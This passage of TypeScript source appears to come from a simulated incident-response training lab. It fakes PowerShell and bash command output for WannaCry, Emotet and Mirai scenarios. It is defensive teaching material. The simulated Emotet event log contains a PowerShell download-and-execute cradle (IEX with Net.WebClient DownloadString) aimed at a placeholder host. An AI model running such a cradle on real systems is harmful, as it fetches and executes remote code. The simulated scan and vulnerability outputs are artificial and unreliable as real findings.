  "get-hotfix": (a, w) => { w.flags.patchChecked = true; const ids = (arg(a, "-id") ?? "").split(",").filter(Boolean); const list = ids.length ? w.win.hotfix.filter((h) => ids.includes(h)) : w.win.hotfix; if (ids.length && !list.length) return { lines: [bad(`Get-HotFix : Cannot find the specified hotfix ${ids.join(", ")}.`)], ok: false }; return table([["Source", "Description", "HotFixID", "InstalledOn"], ["------", "-----------", "--------", "-----------"], ...list.map((h) => ["WIN-LAB", "Security Update", h, "10/12/2026"])], 3); },
  "install-windowsupdate": (a, w) => { const kb = arg(a, "-kbarticleid") ?? "KB4012215"; if (!w.win.hotfix.includes(kb)) w.win.hotfix.push(kb); return [L(`Installed ${kb}`, "ok"), L("A restart is required.", "warn")]; },
  "start-mpscan": (_, w) => {
    const found = w.win.threats.length; const gone = w.win.procs.filter((p) => ["tasksche", "ghtr", "svch0st"].includes(p.name));
    const dets: Detection[] = w.win.threats.map((t) => ({ name: "Full scan", signature: t, sha256: w.win.files["c:/users/analyst/sample.exe"].hash }));
    w.win.threats = []; if (found) { w.win.procs = w.win.procs.filter((p) => !["tasksche", "ghtr", "svch0st"].includes(p.name)); }
    if (!found && !gone.length) w.flags.scanClean = true; // a second scan with nothing to find is how you confirm the machine is clean
    return found ? { lines: [L(`Scan complete. ${found} threat(s) found and remediated.`, "ok")], detections: dets } : [L("Scan complete. No threats found.", "ok")];
  },
  "get-mpthreatdetection": (_, w) => (w.win.threats.length ? w.win.threats.flatMap((t) => [L(`ThreatID           : 2147${fakeHash(t).slice(0, 6).replace(/[a-f]/g, "3")}`), L(`ThreatName         : ${t}`, "crit"), L("ActionSuccess      : False"), L("")]) : [L("(no detections)", "dim")]),
  "test-netconnection": (a, w) => { const host = a.find((x) => !x.startsWith("-")) ?? "", port = arg(a, "-port"); const open = w.caseId === "mirai" && port === "23"; return [L(""), L(`ComputerName     : ${host}`), L(`RemoteAddress    : ${host}`), ...(port ? [L(`RemotePort       : ${port}`), L(`TcpTestSucceeded : ${w.win.adapter && open ? "True" : "False"}`, w.win.adapter && open ? "crit" : "ok")] : [L(`PingSucceeded    : ${w.win.adapter}`)])]; },
  "get-itemproperty": (a, w) => (/\\run\b/i.test(a.join(" ")) ? [L(""), ...Object.entries(w.win.run).map(([k, v]) => L(`${k.padEnd(10)} : ${v}`, k === "a3f9kd2" ? "crit" : "")), L("PSPath     : Microsoft.PowerShell.Core\\Registry::HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")] : { lines: [bad("Get-ItemProperty : Cannot find path because it does not exist.")], ok: false }),
  "get-scheduledtask": (_, w) => table([["TaskPath", "TaskName", "State"], ["--------", "--------", "-----"], ...w.win.tasks.map((t) => ["\\", t.name.replace(/^\\/, ""), "Ready"]), ["\\Microsoft\\Windows\\Defrag\\", "ScheduledDefrag", "Ready"]], 3),
  "get-winevent": (a, w) => { const j = a.join(" "); if (/4104/.test(j)) return w.caseId === "emotet" ? [L("TimeCreated: 11/06/2026 02:11:07   Id: 4104", "warn"), L("Message: Creating Scriptblock text (1 of 1): IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')", "crit")] : [L("(no script blocks)", "dim")]; if (/4625/.test(j)) return Array.from({ length: 5 }, (_, i) => L(`11/06/2026 02:0${i}:11   4625   An account failed to log on. Account: admin  Source: ${ip(i + 9)}`, "warn")); return [L("(no events)", "dim")]; },
  "disable-windowsoptionalfeature": (a, w) => { if (/telnetclient/i.test(a.join(" "))) w.win.telnetClient = false; if (/smb1protocol/i.test(a.join(" "))) w.win.smb1 = false; return [L("Path          :"), L("Online        : True"), L("RestartNeeded : True", "warn")]; },
  "set-mppreference": (a, w) => { if (a.join(" ").toLowerCase().includes("attacksurfacereductionrules")) w.win.asr = true; return []; },
  "set-adaccountpassword": (a) => (a.join(" ").includes("<user>") ? { lines: [bad("Set-ADAccountPassword : Cannot find an object with identity: '<user>'.")], ok: false } : [L("(password reset)", "ok")]),
  "get-content": (a, w) => { const f = w.win.files[winAbs(w.win.cwd, a[0] ?? "")]; return f ? [L(f.text ?? "(binary)")] : { lines: [bad(`Get-Content : Cannot find path '${a[0]}' because it does not exist.`)], ok: false }; },
};
const PS_ALIAS: Record<string, string> = { ls: "get-childitem", dir: "get-childitem", gci: "get-childitem", ps: "get-process", gps: "get-process", cat: "get-content", type: "get-content", gc: "get-content", "sc.exe": "sc" };

/* ---------------------------------------------------------------------- Ubuntu */
const lsl = (w: World, p?: string): string[] => { const d = linAbs(w.lin.cwd, p ?? "."); const kids = new Set<string>(); for (const k of Object.keys(w.lin.files)) if (k.startsWith(`${d}/`)) kids.add(k.slice(d.length + 1).split("/")[0]); return [...kids].sort(); };
const BASH: Record<string, H> = {
  pwd: (_, w) => [L(w.lin.cwd)], whoami: () => [L("analyst")], hostname: () => [L("ubuntu-lab")], uname: (a) => [L(has(a, "-a") ? "Linux ubuntu-lab 6.8.0-45-generic #45-Ubuntu SMP x86_64 GNU/Linux" : "Linux")], date: () => [L("Sat Nov  7 07:12:03 IST 2026")], df: () => [L("Filesystem      Size  Used Avail Use% Mounted on"), L("/dev/sda1        40G   12G   26G  32% /")],
  ls: (a, w) => { const names = lsl(w, a.find((x) => !x.startsWith("-"))); if (!names.length) return { lines: [bad(`ls: cannot access '${a.find((x) => !x.startsWith("-"))}': No such file or directory`)], ok: false }; return has(a, "-l", "-la", "-al") ? [L(`total ${names.length * 4}`), ...names.map((n) => L(`-rw-r--r-- 1 analyst analyst ${String(w.lin.files[linAbs(w.lin.cwd, n)]?.size ?? 4096).padStart(9)} Nov  6 02:14 ${n}`))] : [L(names.join("  "))]; },
  cd: (a, w) => { const d = linAbs(w.lin.cwd, a[0] ?? "~"); if (!Object.keys(w.lin.files).some((k) => k.startsWith(`${d}/`)) && d !== "/home/analyst") return { lines: [bad(`bash: cd: ${a[0]}: No such file or directory`)], ok: false }; w.lin.cwd = d; return []; },
  cat: (a, w) => { const f = w.lin.files[linAbs(w.lin.cwd, a[0] ?? "")]; return f ? [L(f.text ?? "(binary data)")] : { lines: [bad(`cat: ${a[0]}: No such file or directory`)], ok: false }; },
  sha256sum: (a, w) => {
    if (has(a, "-c")) { const f = w.lin.files[linAbs(w.lin.cwd, val(a, "-c") ?? "")]; if (f) w.flags.backupChecked = true; return f ? [L(`${val(a, "-c")}: OK`, "ok")] : { lines: [bad(`sha256sum: ${val(a, "-c")}: No such file or directory`)], ok: false }; }
    const out: Line[] = []; for (const n of a.filter((x) => !x.startsWith("-"))) { const f = w.lin.files[linAbs(w.lin.cwd, n)]; if (f) seen(w, n); out.push(f ? L(`${f.hash}  ${n}`) : bad(`sha256sum: ${n}: No such file or directory`)); } return out.length ? out : usage("sha256sum") ?? [];
  },
  md5sum: (a, w) => a.filter((x) => !x.startsWith("-")).map((n) => { const f = w.lin.files[linAbs(w.lin.cwd, n)]; return f ? L(`${f.hash.slice(0, 32)}  ${n}`) : bad(`md5sum: ${n}: No such file or directory`); }),
  clamscan: (a, w) => clam(a, w.lin.files, (p) => linAbs(w.lin.cwd, p), w.flags),
  freshclam: (_, w) => { w.lin.clam = true; return [L("ClamAV update process started at Sat Nov  7 07:13:01 2026"), L("daily.cld database is up-to-date (version: 27809)", "ok"), L("main.cvd database is up-to-date (version: 62)", "ok")]; },
  grep: (a, w) => {
    const pat = a.find((x) => !x.startsWith("-")); const file = a.filter((x) => !x.startsWith("-"))[1]; if (!pat) return usage("grep") ?? [];
    if (!file) return []; const f = w.lin.files[linAbs(w.lin.cwd, file)]; if (!f) return { lines: [bad(`grep: ${file}: No such file or directory`)], ok: false };
    const text = file.endsWith("auth.log") ? Array.from({ length: 6 }, (_, i) => `Nov  6 02:0${i}:11 ubuntu-lab sshd[2${i}11]: Failed password for root from ${ip(i + 20)} port 5${i}222 ssh2`).join("\n") : f.text ?? "";
    const re = new RegExp(pat.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), has(a, "-i") ? "i" : ""); return text.split("\n").filter((l) => re.test(l) !== has(a, "-v")).map((l) => L(l));
  },
  nmap: (a, w) => {
    const target = a.find((x) => /\d+\.\d+\.\d+\.\d+/.test(x)) ?? "10.0.0.0/24"; const ports = val(a, "-p") ?? "1-1000"; const mirai = w.caseId === "mirai";
    const out = [L("Starting Nmap 7.94 ( https://nmap.org ) at 2026-11-07 07:13 IST")];
    if (a.some((x) => x.includes("smb-vuln-ms17-010"))) return [...out, L("Nmap scan report for 10.0.0.12"), L("PORT    STATE SERVICE"), L("445/tcp open  microsoft-ds"), L("Host script results:"), L("| smb-vuln-ms17-010:", w.caseId === "wannacry" ? "crit" : ""), L(w.caseId === "wannacry" ? "|   VULNERABLE: Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)" : "|   NOT VULNERABLE (patched)", w.caseId === "wannacry" ? "crit" : "ok"), L("|     State: " + (w.caseId === "wannacry" ? "VULNERABLE" : "NOT VULNERABLE")), L("Nmap done: 256 IP addresses (4 hosts up) scanned in 11.82 seconds")];
    if (mirai) { const open = w.lin.telnet; if (!open) w.flags.nmapClean = true; else w.flags.sawTelnet = true; return [...out, ...(open ? ["192.168.1.50", "192.168.1.73"].flatMap((h) => [L(`Nmap scan report for ${h}`), L("Host is up (0.0021s latency)."), L("PORT     STATE SERVICE"), L("23/tcp   open  telnet", "crit"), L("")]) : [L("All scanned ports on hosts are closed or filtered.", "ok")]), L("Nmap done: 256 IP addresses (6 hosts up) scanned in 3.41 seconds")]; }
    return [...out, L(`Nmap scan report for ${target}`), L(`PORT    STATE SERVICE (scanned ${ports})`), L("22/tcp  open  ssh"), L("Nmap done: 1 IP address (1 host up) scanned in 0.91 seconds")];
  },
  ss: (_, w) => { const rows = [["tcp", "LISTEN", "0.0.0.0:22", "0.0.0.0:*", "users:((\"sshd\",pid=811))"], ...(w.lin.telnet ? [["tcp", "LISTEN", "0.0.0.0:23", "0.0.0.0:*", "users:((\"telnetd\",pid=744))"]] : []), ["tcp", "ESTAB", "10.0.0.20:22", "10.0.0.5:51422", "users:((\"sshd\",pid=2204))"]]; const flood = w.lin.bot && !w.lin.ipt.some((r) => /dport.*23/.test(r) && /OUTPUT/.test(r)) && w.lin.link; if (flood) for (let i = 0; i < 9; i++) rows.push(["tcp", "SYN-SENT", `10.0.0.20:4${i}120`, `${ip(i + 40)}:${i % 2 ? 2323 : 23}`, "users:((\"mirai.arm\",pid=913))"]); return table([["Netid", "State", "Local Address:Port", "Peer Address:Port", "Process"], ...rows], 2); },
  ip: (a, w) => { const j = a.join(" "); if (/^link set/.test(j)) { w.lin.link = !/down/.test(j); return []; } return [L("1: lo: <LOOPBACK,UP> mtu 65536"), L(`2: eth0: <BROADCAST,MULTICAST${w.lin.link ? ",UP" : ""}> mtu 1500 state ${w.lin.link ? "UP" : "DOWN"}`), L("    inet 10.0.0.20/24 brd 10.0.0.255 scope global eth0")]; },
  ufw: (a, w) => {
    const j = a.join(" ").toLowerCase();
    if (j.startsWith("status")) return w.lin.ufw ? [L("Status: active"), L(""), L("To                         Action      From"), ...w.lin.ufwRules.map((r) => L(r))] : [L("Status: inactive")];
    if (j.startsWith("deny")) { w.lin.ufwRules.push(`${a[1]}                       DENY        Anywhere`); return [L("Rules updated", "ok")]; }
    if (j.startsWith("allow")) { w.lin.ufwRules.push(`${a[1]}                       ALLOW       Anywhere`); return [L("Rules updated", "ok")]; }
    if (j.startsWith("enable")) { w.lin.ufw = true; return [L("Firewall is active and enabled on system startup", "ok")]; }
    if (j.startsWith("default")) return [L("Default incoming policy changed to 'deny'", "ok"), L("(be sure to update your rules accordingly)", "dim")];
    return usage("ufw") ?? [];
  },
  iptables: (a, w) => { if (has(a, "-l")) return [L("Chain INPUT (policy ACCEPT)"), L("Chain FORWARD (policy ACCEPT)"), ...w.lin.ipt.filter((r) => r.startsWith("FORWARD")).map((r) => L(r)), L("Chain OUTPUT (policy ACCEPT)"), ...w.lin.ipt.filter((r) => r.startsWith("OUTPUT")).map((r) => L(r))]; const chain = a.find((_x, i) => ["-a", "-i"].includes(a[i - 1]?.toLowerCase())) ?? a[1]; w.lin.ipt.push(`${chain} ${a.slice(2).join(" ")}`); return []; },
  systemctl: (a, w) => { const sub = a[0], unit = a.find((x) => x.includes(".")) ?? a[a.length - 1]; if (sub === "status") return [L(`● ${unit} - ${unit.startsWith("telnet") ? "Telnet server" : "service"}`), L(`     Active: ${w.lin.telnet && unit.startsWith("telnet") ? "active (running)" : "inactive (dead)"}`)]; if ((sub === "disable" || sub === "stop") && unit.startsWith("telnet")) { w.lin.telnet = false; return [L(`Removed /etc/systemd/system/sockets.target.wants/${unit}.`)]; } return []; },
  tcpdump: (_, w) => { const out = [L("tcpdump: verbose output suppressed, use -v[v]... for full protocol decode"), L("listening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes")]; if (w.lin.bot && w.lin.link && !w.lin.ipt.some((r) => /OUTPUT/.test(r))) for (let i = 0; i < 6; i++) out.push(L(`07:13:0${i}.1${i}2 IP 10.0.0.20.4${i}120 > ${ip(i + 40)}.${i % 2 ? 2323 : 23}: Flags [S], seq ${1000 + i}, length 0`, "warn")); else out.push(L("(no matching packets)", "dim")); return [...out, L(`${w.lin.bot ? 6 : 0} packets captured`)]; },
  apt: (a, w) => { const sub = a[0]; if (sub === "update") return [L("Hit:1 http://archive.ubuntu.com/ubuntu noble InRelease"), L("Reading package lists... Done"), L("12 packages can be upgraded. Run 'apt list --upgradable' to see them.")]; if (sub === "upgrade") { w.lin.upgraded = true; return [L("Reading package lists... Done"), L("12 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.", "ok")]; } if (sub === "install") { w.lin.clam = true; return [L("Reading package lists... Done"), L(`Setting up ${a.filter((x) => !x.startsWith("-") && x !== "install").join(" ")} ...`, "ok")]; } if (sub === "list") { w.flags.patchChecked = true; } if (sub === "list") return w.lin.upgraded ? [L("Listing... Done")] : [L("Listing... Done"), L("libc6/noble-updates 2.39-0ubuntu8.3 amd64 [upgradable from: 2.39-0ubuntu8.2]"), L("openssl/noble-security 3.0.13-0ubuntu3.4 amd64 [upgradable from: 3.0.13-0ubuntu3.2]")]; return usage("apt") ?? []; },
  last: () => [L("analyst  pts/0  10.0.0.5  Sat Nov  7 07:00   still logged in"), L("reboot   system boot  6.8.0-45-generic Sat Nov  7 06:58   still running")],
  ps: () => [L("USER         PID %CPU %MEM COMMAND"), L("root           1  0.0  0.1 /sbin/init"), L("root         811  0.0  0.2 sshd: /usr/sbin/sshd"), L("analyst     2204  0.0  0.1 -bash")],
  reboot: (_, w) => { w.lin.bot = false; return [L("Connection to ubuntu-lab closed by remote host.", "warn"), L(w.lin.telnet ? "(rebooted: the in-memory bot is gone, but telnet is still open with default credentials, so it will return.)" : "(rebooted: the in-memory bot is gone and telnet is off.)", w.lin.telnet ? "warn" : "ok")]; },
  python: (a, w) => NATIVE.python(a, w), python3: (a, w) => NATIVE.python(a, w),
  journalctl: () => [L("-- no entries --", "dim")], echo: (a) => [L(a.join(" "))], history: () => [], clear: () => ({ lines: [], clear: true }),
};

/* ---------------------------------------------------------------------- pipes */
function grepPipe(a: string[], lines: Line[], win: boolean): Line[] {
  let terms: string[]; let ci = !win; const rest: string[] = [];
  let begin = false;
  for (const x of a) { const l = x.toLowerCase(); if (l === "/i" || l === "-i") ci = true; else if (l === "/r" || l === "/b" || l === "-n") { if (l === "/b") begin = true; } else if (l === "-v") rest.push("-v"); else if (l.startsWith("/c:")) rest.push(x.slice(3)); else if (!x.startsWith("/")) rest.push(x); }
  const inv = rest.includes("-v"); terms = rest.filter((x) => x !== "-v"); if (!terms.length) return lines;
  if (win && !a.some((x) => x.toLowerCase().startsWith("/c:"))) terms = terms.flatMap((x) => x.split(/\s+/).filter(Boolean));
  else terms = [terms.join(" ")];
  const hit = (t: string) => { const s = ci ? t.toLowerCase() : t; return terms.some((p) => { const q = ci ? p.toLowerCase() : p; return begin ? s.startsWith(q) : s.includes(q); }); };
  return lines.filter((l) => hit(l.t) !== inv);
}
function pipe(cmd: string, lines: Line[], sh: Sh): Line[] | null {
  const [n0, ...a] = tokens(cmd); const n = (n0 ?? "").toLowerCase();
  if (["grep", "findstr", "select-string"].includes(n)) return grepPipe(a.filter((x) => x.toLowerCase() !== "-pattern"), lines, n !== "grep");
  if (n === "find") { if (a.some((x) => x.toLowerCase() === "/c")) return [L(String(lines.length))]; return grepPipe(a, lines, true); }
  if (n === "head") { const k = parseInt((a.find((x) => /^-?\d+$/.test(x)) ?? "10").replace("-", ""), 10); return lines.slice(0, k); }
  if (n === "tail") { const k = parseInt((a.find((x) => /^-?\d+$/.test(x)) ?? "10").replace("-", ""), 10); return lines.slice(-k); }
  if (n === "wc") return [L(String(lines.length))];
  if (n === "sort-object" && a.some((x) => x.toLowerCase() === "cpu") && lines[0]?.t.includes("CPU(s)")) return [...lines.slice(0, 2), ...lines.slice(2).sort((x, y) => parseFloat(y.t.trim().split(/\s+/)[4]) - parseFloat(x.t.trim().split(/\s+/)[4]))];
  if (n === "sort" || n === "sort-object") return lines.length > 2 && sh === "ps" ? [...lines.slice(0, 2), ...lines.slice(2).sort((x, y) => x.t.localeCompare(y.t))] : [...lines].sort((x, y) => x.t.localeCompare(y.t));
  if (n === "uniq") return lines.filter((l, i) => i === 0 || l.t !== lines[i - 1].t);
  if (n === "measure-object") return [L(""), L(`Count    : ${Math.max(0, lines.length - (lines[1]?.t.startsWith("--") ? 2 : 0))}`), L("Average  :"), L("Sum      :")];
  if (n === "select-object" || n === "select") { const k = a.findIndex((x) => x.toLowerCase() === "-first"); if (k >= 0) return [...lines.slice(0, 2), ...lines.slice(2, 2 + parseInt(a[k + 1], 10))];
    const col = a.find((x) => !x.startsWith("-")); const m = col ? lines.map((l) => new RegExp(`^${col}\\s*:\\s*(.*)$`, "i").exec(l.t)).find(Boolean) : null; if (col && m) return [L(""), L(col), L("-".repeat(col.length)), L(m[1].padStart(col.length))]; return lines; }
  if (n === "where-object") return a.join(" ").includes("-notlike") ? lines.filter((l) => !l.t.includes("\\Microsoft\\")) : lines;
  if (n === "out-string" || n === "format-table" || n === "ft") return lines;
  return null;
}
const splitPipes = (s: string) => s.split(/\|(?=(?:[^"']|"[^"]*"|'[^']*')*$)/);
const splitAnd = (s: string) => s.split("&&");

/* ---------------------------------------------------------------------- entry points */
function one(raw: string, w: World, sh: Sh): Out {
  const toks = tokens(raw); if (!toks.length) return { lines: [] };
  let name = toks[0]; let a = toks.slice(1);
  if (sh === "bash" && name === "sudo") { name = a[0] ?? ""; a = a.slice(1); }
  const key = name.toLowerCase();
  if (key === "clear" || key === "cls") return { lines: [], clear: true };
  if (a.some((x) => x === "--help" || x === "-?" || x === "/?" || x === "-h")) { const u = rawUsage(name); if (u) return { lines: shortHelp(name, u).map((t, i) => L(t, i === 0 ? "ok" : t.startsWith("usage:") || /^(options|example):$/.test(t) ? "dim" : undefined)) }; }
  if (key === "man" || key === "get-help" || (sh === "cmd" && key === "help" && a.length)) {
    const target = a.find((x) => !x.startsWith("-"));
    if (!target) return { lines: [bad(key === "man" ? "What manual page do you want? For example: man nmap" : `${name} <command>, for example ${name} Get-Process`)], ok: false };
    const u = rawUsage(target);
    if (!u && !docFor(target)) return { lines: [bad(key === "man" ? `No manual entry for ${target}` : `${name} : No help found for ${target}.`)], ok: false };
    return { lines: manPage(target, u ?? target, sh).map((t) => L(t, /^[A-Z ]+$/.test(t) && t.trim() ? "ok" : undefined)) };
  }
  if (key === "help" || key === "?") return { lines: [L("Commands you can use here (add --help for the flags of one):", "dim"), ...names(sh).map((n) => L(`  ${n.padEnd(34)}${usage(n)?.[0].t.replace("usage: ", "") ?? ""}`.trimEnd()))] };
  let h: H | undefined;
  if (sh === "bash") h = BASH[key];
  else if (sh === "ps") { const k = PS_ALIAS[key] ?? key; h = PS[k] ?? NATIVE[k]; }
  else h = NATIVE[key] ?? (key === "type" ? ((b: string[], x: World) => PS["get-content"](b, x)) : undefined);
  if (!h) {
    const msg = sh === "bash" ? `${name}: command not found` : sh === "cmd" ? `'${name}' is not recognized as an internal or external command,\noperable program or batch file.` : `${name} : The term '${name}' is not recognized as the name of a cmdlet, function, script file, or operable program.`;
    return { lines: msg.split("\n").map(bad), unknown: true, ok: false };
  }
  const r = h(a, w); const out: Out = Array.isArray(r) ? { lines: r } : r;
  return { ...out, ok: out.ok ?? true };
}
export function execLab(w: World, sh: Sh, input: string): Out {
  const text = input.trim(); if (!text) return { lines: [] };
  let all: Line[] = []; let unknown = false; const detections: Detection[] = [];
  for (const seg of splitAnd(text)) {
    const [head, ...pipes] = splitPipes(seg);
    const r = one(head.trim(), w, sh); unknown ||= !!r.unknown; detections.push(...(r.detections ?? []));
    if (r.clear) return r;
    const errs = r.ok === false && pipes.length ? r.lines : [];
    let lines = errs.length ? [] : r.lines;
    for (const p of pipes) { const f = pipe(p.trim(), lines, sh); if (!f) { lines = [bad(`${tokens(p)[0] ?? ""}: cannot be used after a pipe here. Try grep, head, tail, wc, sort, findstr or Select-Object.`)]; break; } lines = f; }
    all = [...all, ...errs, ...lines];
    if (r.ok === false) break;
  }
  return { lines: all, unknown, detections };
}
export function promptFor(w: World, sh: Sh): string {
  if (sh === "bash") return `analyst@ubuntu-lab:${w.lin.cwd === "/home/analyst" ? "~" : w.lin.cwd}$`;
  return sh === "ps" ? `PS ${w.win.cwd}>` : `${w.win.cwd}>`;
}
export function names(sh: Sh): string[] {
  const set = sh === "bash" ? Object.keys(BASH) : sh === "ps" ? [...Object.keys(PS).map((k) => Object.keys(HELP).find((h) => h.toLowerCase() === k) ?? k), ...Object.keys(NATIVE)] : Object.keys(NATIVE);
  return [...new Set(set)].filter((n) => !n.endsWith(".exe") && !["python3"].includes(n)).sort((a, b) => a.localeCompare(b));
}
export function completeLab(w: World, sh: Sh, line: string): string[] {
  const idx = line.lastIndexOf(" "); const before = line.slice(0, idx + 1), last = line.slice(idx + 1);
  if (idx < 0) return line ? [...names(sh), "clear", "help"].filter((n) => n.toLowerCase().startsWith(line.toLowerCase())) : [];
  const files = sh === "bash" ? lsl(w) : Object.keys(w.win.files).filter((k) => k.startsWith(`${norm(w.win.cwd)}/`)).map((k) => k.slice(norm(w.win.cwd).length + 1).split("/")[0]);
  return [...new Set(files)].filter((f) => f.toLowerCase().startsWith(last.replace(/^\.[\\/]/, "").toLowerCase()) && last).map((f) => before + f);
}
export const bannerFor = (sh: Sh): Line[] => (sh === "bash"
  ? [L("Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-45-generic x86_64)"), L("type help for commands, <command> --help for flags, man <command> for the manual", "dim")]
  : sh === "ps"
    ? [L("Windows PowerShell"), L("Copyright (C) Microsoft Corporation. All rights reserved."), L(""), L("type help for commands, <command> --help for flags, Get-Help <command> for the manual", "dim")]
    : [L("Microsoft Windows [Version 10.0.19045.5011]"), L("(c) Microsoft Corporation. All rights reserved."), L(""), L("type help for commands, <command> /? for flags, help <command> for the manual", "dim")]);
